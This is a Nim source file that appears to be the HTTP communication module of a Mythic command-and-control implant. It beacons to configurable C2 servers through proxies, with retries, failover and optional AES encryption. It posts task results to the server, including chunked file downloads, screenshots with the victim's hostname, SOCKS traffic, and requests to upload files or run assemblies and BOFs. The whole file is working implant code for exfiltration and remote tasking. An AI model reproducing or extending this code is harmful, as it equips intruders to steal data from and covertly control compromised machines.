import base64
import strutils
import asyncdispatch
import httpclient
import options
import config
import resilience
import debug
from checkin import getHostName
from task import Job, SocksMsg, `$`
import json
import uri
import tables
when defined(AESPSK):
    from crypto import encryptStr,decryptStr
    from uri import decodeUrl

proc Fetch*(curConfig: Config, bdata: string, isGet: bool): Future[Option[string]] {.async.} =
    ## Fetch with per-request timeout, retry/backoff and server failover.
    ## Iterates over all server candidates; returns none(string) when every
    ## server x (MaxRetries + 1) combination has been exhausted.
    let dataToSend = when defined(AESPSK): encryptStr(curConfig.PayloadUUID, curConfig.Psk, bdata) else: bdata
    for serverIdx in 0 ..< curConfig.Servers.len:
        for attempt in 0 ..< curConfig.MaxRetries + 1:
            var client: AsyncHttpClient = nil
            try:
                var proxySet = false
                var myProxy : Proxy
                debug "CurConfig.ProxyAddress: ", curConfig.ProxyAddress
                if(len(curConfig.ProxyAddress) > 1):
                    myProxy = newProxy(curConfig.ProxyAddress, curConfig.ProxyUser & ":" & curConfig.ProxyPassword)
                    proxySet = true
                debug "Creating client, is proxyset? ", $(proxySet)
                # check if config.hostheader is set and if it is add httpheader check here
                client = if proxySet: newAsyncHttpClient(if len(curConfig.UserAgent) > 0: curConfig.UserAgent else: defUserAgent, proxy = myProxy) else: newAsyncHttpClient(if len(curConfig.UserAgent) > 0: curConfig.UserAgent else:defUserAgent)
                # merge into existing headers — assigning a new table would drop
                # the User-Agent and any other defaults
                if(len(curConfig.HostHeader) > 0):
                    client.headers["Host"] = curConfig.HostHeader

                let serverUrl = parseUri(curConfig.Servers[serverIdx].Domain)
                var raw: string
                if isGet:
                    # Mythic expects URL-safe base64 in GET query params and
                    # standard base64 in POST bodies; all call sites produce
                    # standard, so convert the alphabet here for GET
                    let urlSafeData = dataToSend.replace('+', '-').replace('/', '_')
                    let fullUrl = $(serverUrl / curConfig.GetUrl ? {curConfig.Param: urlSafeData})
                    debug "get url: ", fullUrl
                    let r = await withTimeoutMs(client.getContent(fullUrl), curConfig.TimeoutMs)
                    if r.isNone:
                        raise newException(IOError, "GET request timed out to " & $serverUrl)
                    raw = r.unsafeGet()
                else:
                    let fullUrl = $(serverUrl / curConfig.PostUrl)
                    debug "post url: ", fullUrl
                    let r = await withTimeoutMs(client.postContent(fullUrl, dataToSend), curConfig.TimeoutMs)
                    if r.isNone:
                        raise newException(IOError, "POST request timed out to " & $serverUrl)
                    raw = r.unsafeGet()

                debug "Just received data back from get or post request: ", raw
                close(client)
                when defined(AESPSK):
                    raw = decryptStr(curConfig.PayloadUUID, curConfig.Psk, raw)
                # Success — return the result
                return some(raw)
            except CatchableError:
                let err = getCurrentExceptionMsg()
                stderr.writeLine "[Fetch] Server ", serverIdx, " attempt ", attempt, " failed: ", err
                # Close client before retry
                if client != nil:
                    try:
                        close(client)
                    except CatchableError:
                        discard

                # Don't sleep on the last attempt
                if attempt < curConfig.MaxRetries:
                    let delay = backoffDelay(attempt, curConfig)
                    await sleepAsync(delay)

            # Mark this server as attempted
            inc curConfig.Servers[serverIdx].Count

    # All servers + retries exhausted
    stderr.writeLine "[Fetch] All servers exhausted after ", curConfig.MaxRetries, " retries each"
    return none(string)

proc postUp*(curConfig: Config, results: seq[Job], socks_out: Table[int, SocksMsg]): Future[tuple[postupResp: string, resSeq: seq[Job]]] {.async.} =
    var newJobSeq: seq[Job]
    var isDownloadFirst = false
    var taskTable = initTable[string, Job]()
    try:
        if (len(results) > 0 or len(socks_out) > 0):
            let respJson = %*{"action" : "post_response", "responses": [], "socks": []}
            for i in 0..len(results)-1:
                var job = results[i]
                debug "Got job: ", $(job)
                var jNode: JsonNode
                if job.Download or job.Screenshot:
                    if len(job.FileId) == 0:
                        jNode = %*
                            {
                                    "total_chunks": job.TotalChunks,
                                    "task_id": job.TaskId,
                                    "full_path": job.Path,
                                    "host": getHostname(),
                                    "is_screenshot": job.Screenshot
                            }
                        # Add this index to indices as we need to parse the result later and then add to resSeq
                        # also need to toggle flag as this is first time downloading need to parse file_id
                        isDownloadFirst = true
                        taskTable[job.TaskId] = job
                    elif job.ChunkNum == job.TotalChunks:
                        jNode = %*
                            {
                                    "total_chunks": job.TotalChunks,
                                    "file_id": job.FileId,
                                    "user_output": job.Response.decode(), #& job.FileId,
                                    "task_id": job.TaskId,
                                    "full_path": job.Path,
                                    "success": job.Success,
                                    "chunk_num": job.ChunkNum,
                                    "chunk_data": job.Response,
                                    "completed": job.Completed
                            }
                    else:
                        debug "ChunkNum: ", job.ChunkNum
                        debug "TotalChunks: ", job.TotalChunks
                        jNode = %*
                            {
                                    "task_id": job.TaskId,
                                    "file_id": job.FileId,
                                    "user_output": job.Response.decode(),
                                    "full_path": job.Path,
                                    "success": job.Success,
                                    "chunk_num": job.ChunkNum,
                                    "chunk_data": job.Response,
                                    "completed": job.Completed
                            }
                        newJobSeq.add(job)
                elif (job.Upload or job.ExeAsm or job.Bof) and (job.Completed == false):
                    jNode = %*
                            {
                            "upload": {
                                    "file_id": job.FileId,
                                    "chunk_size": curConfig.ChunkSize,
                                    "chunk_num": job.ChunkNum,
                                    "full_path": job.Path,
                            },
                            "task_id": job.TaskId
                            }
                    debug "build the upload json: ", jNode
                    newJobSeq.add(job)
                else:
                    jNode = %*
                            {
                                    "task_id": job.TaskId,
                                    "user_output": job.Response,
                                    "success": job.Success,
                                    "completed": job.Completed
                            }
                respJson["responses"].add(jNode)
            debug "message: ", $(respJson)
            let data = when defined(AESPSK): $(respJson) else: encode(curConfig.PayloadUUID & $(respJson), false)
            let fetchResult = await Fetch(curConfig, data, false)
            if fetchResult.isNone:
                # Server failed — preserve jobs so they are retried next cycle
                return (postupResp: "All servers exhausted", resSeq: results)
            let fetchData = fetchResult.unsafeGet()
            if isDownloadFirst:
                # Indicates json response needs to be parsed for file_id
                let parsedJson = when defined(AESPSK): parseJson(fetchData[36 .. ^1]) else: parseJson(decode(fetchData)[36 .. ^1])
                debug "parsed Json: ", $(parsedJson)
                for resp in parsedJson["responses"].getElems():
                    # check if taskid is in dictionary if so
                    # extract file_id value and set it equal to correct Job
                    let jtaskid = resp["task_id"].getStr()
                    if taskTable.hasKey(jtaskid):
                        debug "key has been found in dict: here is resp: ", $(resp)
                        let file_id = resp["file_id"].getStr()
                        var jobValue = taskTable[jtaskid]
                        jobValue.FileId = file_id
                        debug "updated fileid in jobValue, adding it to newJobSeq ", $(jobValue)
                        newJobSeq.add(jobValue)

            result = (postupResp: fetchData, resSeq: newJobSeq)
        else:
            result = (postupResp: "No new jobs", resSeq: newJobSeq)
    except CatchableError:
        let
            e = getCurrentException()
            msg = getCurrentExceptionMsg()
        result = (postupResp: "An exception has occurred when attempting to do a POST request: " & repr(e) & " with message " & msg, resSeq: newJobSeq)
